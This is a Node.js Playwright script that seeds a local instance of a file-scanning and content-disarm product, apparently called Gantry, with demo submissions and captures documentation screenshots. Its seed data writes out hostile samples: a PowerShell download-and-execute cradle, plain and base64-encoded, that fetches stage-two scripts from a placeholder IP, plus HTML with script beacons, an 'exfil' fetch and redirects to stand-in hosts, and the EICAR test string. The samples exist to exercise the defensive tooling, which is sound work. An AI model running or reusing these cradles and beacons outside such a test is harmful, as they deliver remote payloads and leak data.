#!/usr/bin/env node
/**
 * Reproducible Gantry README & Docs screenshot generator.
 * Spins up an isolated temporary Gantry instance, seeds realistic demo data
 * (malicious ZIP with PowerShell & EICAR, benign PDF/text, CDR sanitization,
 * Gatekeeper evaluation, Cross-Domain Quarantine hold, External Share, and SIEM sink),
 * and captures high-DPI screenshots into docs/assets/screenshots/.
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { chromium } from '@playwright/test';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, '..', '..');
const OUT_DIR = path.join(REPO_ROOT, 'docs', 'assets', 'screenshots');

const PORT = Number(process.env.GANTRY_SHOT_PORT || 18197);
const ICAP_PORT = Number(process.env.GANTRY_SHOT_ICAP_PORT || 11347);
const BASE_URL = `http://127.0.0.1:${PORT}`;
const ADMIN_PASS = 'gantry-demo-screenshots-2026';

function resolveGantryBinary() {
  const candidates = [
    process.env.GANTRY_BIN,
    process.env.CARGO_TARGET_DIR && path.join(process.env.CARGO_TARGET_DIR, 'release', 'gantry'),
    process.env.CARGO_TARGET_DIR && path.join(process.env.CARGO_TARGET_DIR, 'debug', 'gantry'),
    path.join(os.homedir(), '.cache', 'agent-cargo-target', 'release', 'gantry'),
    path.join(os.homedir(), '.cache', 'agent-cargo-target', 'debug', 'gantry'),
    path.join(REPO_ROOT, 'target', 'release', 'gantry'),
    path.join(REPO_ROOT, 'target', 'debug', 'gantry'),
  ].filter(Boolean);
  for (const c of candidates) {
    if (fs.existsSync(c)) return c;
  }
  throw new Error('Could not locate compiled gantry binary. Run `cargo build --bin gantry` first.');
}

function resolveChrome() {
  if (process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH) {
    return process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH;
  }
  try {
    const p = chromium.executablePath();
    if (p && fs.existsSync(p)) return p;
  } catch {}
  const cacheRoots = [
    path.join(os.homedir(), 'Library', 'Caches', 'ms-playwright'),
    path.join(os.homedir(), '.cache', 'ms-playwright'),
  ];
  for (const root of cacheRoots) {
    if (!fs.existsSync(root)) continue;
    for (const d of fs.readdirSync(root).filter((x) => x.startsWith('chromium-')).sort().reverse()) {
      for (const rel of [
        'chrome-mac-arm64/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing',
        'chrome-mac-x64/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing',
        'chrome-linux/chrome',
      ]) {
        const candidate = path.join(root, d, rel);
        if (fs.existsSync(candidate)) return candidate;
      }
    }
  }
  const macChrome = '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome';
  if (fs.existsSync(macChrome)) return macChrome;
  return undefined;
}

// Build a valid minimal uncompressed ZIP archive (store method 0) in pure JS
function crc32(buf) {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    c ^= buf[i];
    for (let j = 0; j < 8; j++) {
      c = (c >>> 1) ^ (c & 1 ? 0xedb88320 : 0);
    }
  }
  return (c ^ 0xffffffff) >>> 0;
}

function makeZip(entries) {
  const localParts = [];
  const centralParts = [];
  let offset = 0;
  for (const { name, content } of entries) {
    const nameBuf = Buffer.from(name, 'utf8');
    const dataBuf = Buffer.isBuffer(content) ? content : Buffer.from(content, 'utf8');
    const crc = crc32(dataBuf);

    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt16LE(0, 6);
    lh.writeUInt16LE(0, 8);
    lh.writeUInt16LE(0, 10);
    lh.writeUInt16LE(0, 12);
    lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(dataBuf.length, 18);
    lh.writeUInt32LE(dataBuf.length, 22);
    lh.writeUInt16LE(nameBuf.length, 26);
    lh.writeUInt16LE(0, 28);
    localParts.push(lh, nameBuf, dataBuf);

    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4);
    ch.writeUInt16LE(20, 6);
    ch.writeUInt16LE(0, 8);
    ch.writeUInt16LE(0, 10);
    ch.writeUInt16LE(0, 12);
    ch.writeUInt16LE(0, 14);
    ch.writeUInt32LE(crc, 16);
    ch.writeUInt32LE(dataBuf.length, 20);
    ch.writeUInt32LE(dataBuf.length, 24);
    ch.writeUInt16LE(nameBuf.length, 28);
    ch.writeUInt16LE(0, 30);
    ch.writeUInt16LE(0, 32);
    ch.writeUInt16LE(0, 34);
    ch.writeUInt16LE(0, 36);
    ch.writeUInt32LE(0, 38);
    ch.writeUInt32LE(offset, 42);
    centralParts.push(ch, nameBuf);

    offset += lh.length + nameBuf.length + dataBuf.length;
  }
  const cd = Buffer.concat(centralParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cd.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);
  return Buffer.concat([...localParts, cd, eocd]);
}

async function apiLogin(user, password) {
  const res = await fetch(`${BASE_URL}/api/v4/auth/login/`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Origin: BASE_URL },
    body: JSON.stringify({ user, password }),
  });
  if (!res.ok) throw new Error(`Login failed for ${user}: ${res.status}`);
  const setCookie = res.headers.get('set-cookie') || '';
  return setCookie.split(';')[0];
}

async function submitFile(cookie, filename, buffer, metadata) {
  const fd = new FormData();
  fd.append('bin', new Blob([buffer]), filename);
  fd.append('json', JSON.stringify(metadata));
  const res = await fetch(`${BASE_URL}/api/v4/submit/`, {
    method: 'POST',
    headers: { Cookie: cookie, Origin: BASE_URL },
    body: fd,
  });
  const json = await res.json();
  if (!res.ok) throw new Error(`Submit ${filename} failed: ${JSON.stringify(json)}`);
  return json.api_response.sid;
}

async function waitForSubmission(cookie, sid) {
  for (let i = 0; i < 60; i++) {
    const res = await fetch(`${BASE_URL}/api/v4/submission/${sid}/`, {
      headers: { Cookie: cookie },
    });
    const json = await res.json();
    if (json?.api_response?.state === 'completed') return json.api_response;
    await new Promise((r) => setTimeout(r, 250));
  }
  throw new Error(`Submission ${sid} did not complete in time`);
}

async function main() {
  fs.mkdirSync(OUT_DIR, { recursive: true });
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'gantry-screenshots-'));
  const bin = resolveGantryBinary();
  console.log(`Starting Gantry (${bin}) on ${BASE_URL} (ICAP :${ICAP_PORT})...`);

  const srv = spawn(
    bin,
    [
      '--bind',
      `127.0.0.1:${PORT}`,
      '--data-dir',
      tmpDir,
      '--admin-password',
      ADMIN_PASS,
      '--icap-bind',
      `127.0.0.1:${ICAP_PORT}`,
    ],
    { stdio: 'ignore' }
  );

  try {
    for (let i = 0; i < 60; i++) {
      try {
        if ((await fetch(`${BASE_URL}/healthz`)).ok) break;
      } catch {}
      await new Promise((r) => setTimeout(r, 250));
    }

    const adminCookie = await apiLogin('admin', ADMIN_PASS);

    // Seed secondary analyst account for realistic two-person SoD quarantine items
    await fetch(`${BASE_URL}/api/v4/user/analyst`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Cookie: adminCookie,
        Origin: BASE_URL,
      },
      body: JSON.stringify({
        uname: 'analyst',
        name: 'Maya Chen',
        email: 'maya.chen@agency.example',
        password: 'analyst-demo-password-2026',
        classification: 'TLP:AMBER',
        is_admin: false,
        roles: ['submitter', 'analyst'],
      }),
    });
    const analystCookie = await apiLogin('analyst', 'analyst-demo-password-2026');

    // Seed SIEM sink for Status screenshot
    await fetch(`${BASE_URL}/api/v4/system/sinks/`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Cookie: adminCookie,
        Origin: BASE_URL,
      },
      body: JSON.stringify({
        name: 'SOC Sentinel CEF Forwarder',
        kind: 'cef_syslog',
        host: '198.51.100.10',
        port: 514,
        protocol: 'tcp',
        min_score: 100,
      }),
    });

    // Seed realistic submissions
    const psInner =
      "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.42/stage2.ps1')";
    const utf16B64 = Buffer.from(psInner, 'utf16le').toString('base64');
    const psScript = [
      '# Quarterly invoice macro stager',
      `powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ${utf16B64}`,
      '$wc = New-Object System.Net.WebClient',
      "Invoke-Expression ($wc.DownloadString('http://198.51.100.42/payload.ps1'))",
    ].join('\n');
    const eicar = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    const suspiciousZip = makeZip([
      { name: 'invoice-2026-Q4.ps1', content: psScript },
      { name: 'attachments/eicar-drop.com', content: eicar },
      {
        name: 'attachments/notice.html',
        content:
          '<html><body><p>Remittance advice</p><script>fetch("http://198.51.100.42/beacon")</script></body></html>',
      },
    ]);

    const malSid = await submitFile(adminCookie, 'Q4-Remittance-Bundle.zip', suspiciousZip, {
      description: 'Inbound mail gateway attachment — suspicious remittance archive',
      classification: 'TLP:AMBER',
      generate_alert: true,
    });
    const psSid = await submitFile(adminCookie, 'update-policy.ps1', Buffer.from(psScript), {
      description: 'PowerShell cradle carved from endpoint triage',
      classification: 'TLP:AMBER',
      generate_alert: true,
    });
    const htmlSid = await submitFile(
      adminCookie,
      'vendor-portal-form.html',
      Buffer.from(
        '<!doctype html><html><body><h2>Vendor Onboarding</h2><script>document.location="http://198.51.100.42/phish"</script><iframe src="https://evil.example/frame"></iframe></body></html>'
      ),
      {
        description: 'External web portal HTML submission with embedded script',
        classification: 'TLP:GREEN',
        generate_alert: true,
      }
    );
    const cleanSid = await submitFile(
      adminCookie,
      'board-minutes-2026.txt',
      Buffer.from('Quarterly Risk & Compliance Committee Minutes — Approved.\nNo active content.\n'),
      {
        description: 'Routine board briefing document',
        classification: 'TLP:CLEAR',
      }
    );

    await Promise.all([
      waitForSubmission(adminCookie, malSid),
      waitForSubmission(adminCookie, psSid),
      waitForSubmission(adminCookie, htmlSid),
      waitForSubmission(adminCookie, cleanSid),
    ]);

    // Seed two cross-domain quarantine items submitted by `analyst` so `admin` can review under SoD
    for (const item of [
      {
        filename: 'briefing-extract-secret-to-protected.csv',
        content: 'name,email,aws_key\nAlex,alex@agency.example,AKIAIOSFODNN7EXAMPLE\n',
        direction: 'high_to_low',
        source_domain: 'secret',
        target_domain: 'protected',
        classification: 'TLP:AMBER',
        target_classification: 'TLP:GREEN',
        policy: 'bidirectional-controlled',
        urgent: true,
      },
      {
        filename: 'partner-manifest-q4.html',
        content: '<html><body><p>External partner dossier</p><script>console.log("strip")</script></body></html>',
        direction: 'high_to_low',
        source_domain: 'internal',
        target_domain: 'external',
        classification: 'TLP:AMBER',
        target_classification: 'TLP:CLEAR',
        policy: 'external-exchange',
        urgent: false,
      },
    ]) {
      const fd = new FormData();
      fd.append('bin', new Blob([item.content]), item.filename);
      fd.append('filename', item.filename);
      fd.append('policy', item.policy);
      fd.append('profile', 'default');
      fd.append('source_domain', item.source_domain);
      fd.append('target_domain', item.target_domain);
      fd.append('classification', item.classification);
      fd.append('target_classification', item.target_classification);
      fd.append('retention_purpose', 'Cross-domain governance review');
      fd.append('urgent', String(item.urgent));
      await fetch(`${BASE_URL}/api/v4/transfer/submit`, {
        method: 'POST',
        headers: { Cookie: analystCookie, Origin: BASE_URL },
        body: fd,
      });
    }

    // Seed an external dropbox share
    await fetch(`${BASE_URL}/api/v4/shares`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Cookie: adminCookie,
        Origin: BASE_URL,
      },
      body: JSON.stringify({
        entity_name: 'APRA Regulated Entity — BankCo Pty Ltd',
        folder_label: '2026-Q4-prudential-returns',
        mode: 'write_only',
        expires_in_hours: 168,
        max_uses: 10,
        passphrase: 'demo-dropbox-passphrase',
        profile_name: 'zero-trust',
        classification: 'TLP:AMBER',
        retention_days: 90,
        retention_purpose: 'Statutory quarterly reporting intake',
      }),
    });

    const browser = await chromium.launch({ executablePath: resolveChrome() });
    const context = await browser.newContext({
      viewport: { width: 1440, height: 900 },
      deviceScaleFactor: 2,
    });
    const page = await context.newPage();

    // 00 - Login screen
    await page.goto(`${BASE_URL}/login`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(300);
    await page.screenshot({ path: path.join(OUT_DIR, '00-login.png') });
    console.log('Captured 00-login.png');

    // Sign in through the real Login UI
    await page.locator('#login-username').fill('admin');
    await page.locator('#login-password').fill(ADMIN_PASS);
    await page.getByRole('button', { name: 'Sign in' }).click();
    await page.waitForSelector('h1:has-text("Overview")');
    await page.waitForTimeout(500);

    // 01 - Overview Dashboard
    await page.screenshot({ path: path.join(OUT_DIR, '01-dashboard.png') });
    console.log('Captured 01-dashboard.png');

    // 02 - Submission Detail (nested ZIP with PowerShell + EICAR + HTML)
    await page.goto(`${BASE_URL}/submission/${malSid}`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(600);
    await page.screenshot({ path: path.join(OUT_DIR, '02-submission-detail.png') });
    console.log('Captured 02-submission-detail.png');

    // 03 - Clean File CDR Workbench (with real sanitized output)
    await page.goto(`${BASE_URL}/clean`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(300);
    await page.locator('input[type="file"]').setInputFiles({
      name: 'Q4-Vendor-Statement.html',
      mimeType: 'text/html',
      buffer: Buffer.from(
        '<!doctype html><html><head><title>Q4 Statement</title></head><body onload="beacon()"><h1>Statement #4821</h1><script>fetch("http://198.51.100.42/exfil")</script><iframe src="https://evil.example/loader"></iframe><a href="javascript:void(0)">Download receipt</a><p>Balance due: $14,200.00</p></body></html>'
      ),
    });
    await page.getByRole('button', { name: /Clean & rebuild/i }).click();
    await page.waitForSelector('text=Sanitised', { timeout: 15_000 });
    await page.waitForTimeout(400);
    await page.screenshot({ path: path.join(OUT_DIR, '03-cdr-disarm.png') });
    console.log('Captured 03-cdr-disarm.png');

    // 04 - Alerts Triage Queue & Slide-Over Drawer
    await page.goto(`${BASE_URL}/alerts`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(500);
    const firstRow = page.locator('tbody tr').first();
    if (await firstRow.isVisible()) {
      await firstRow.click();
      await page.waitForTimeout(400);
    }
    await page.screenshot({ path: path.join(OUT_DIR, '04-alerts-triage.png') });
    console.log('Captured 04-alerts-triage.png');

    // 05 - Analysis Services (all 14 pure-Rust services)
    await page.goto(`${BASE_URL}/manage/services`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(400);
    await page.screenshot({ path: path.join(OUT_DIR, '05-services.png') });
    console.log('Captured 05-services.png');

    // 06 - System Status (ICAP, OpenAPI 3.1, SIEM sinks)
    await page.goto(`${BASE_URL}/status`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(500);
    await page.screenshot({ path: path.join(OUT_DIR, '06-siem-status.png') });
    console.log('Captured 06-siem-status.png');

    // 07 - CDR Policies
    await page.goto(`${BASE_URL}/manage/policies`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(400);
    await page.screenshot({ path: path.join(OUT_DIR, '07-cdr-policies.png') });
    console.log('Captured 07-cdr-policies.png');

    // 08 - Gatekeeper Workbench (with live evaluation)
    await page.goto(`${BASE_URL}/gatekeeper`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(400);
    await page.screenshot({ path: path.join(OUT_DIR, '08-gatekeeper.png') });
    console.log('Captured 08-gatekeeper.png');

    // 09 - Cross-Domain Transfers & Quarantine Queue (with pending SoD item selected)
    await page.goto(`${BASE_URL}/transfers`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(500);
    const firstQItem = page.locator('text=briefing-extract-secret-to-protected.csv').first();
    if (await firstQItem.isVisible()) {
      await firstQItem.click();
      await page.waitForTimeout(300);
    }
    await page.screenshot({ path: path.join(OUT_DIR, '09-transfers.png') });
    console.log('Captured 09-transfers.png');

    await browser.close();
  } finally {
    srv.kill('SIGTERM');
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
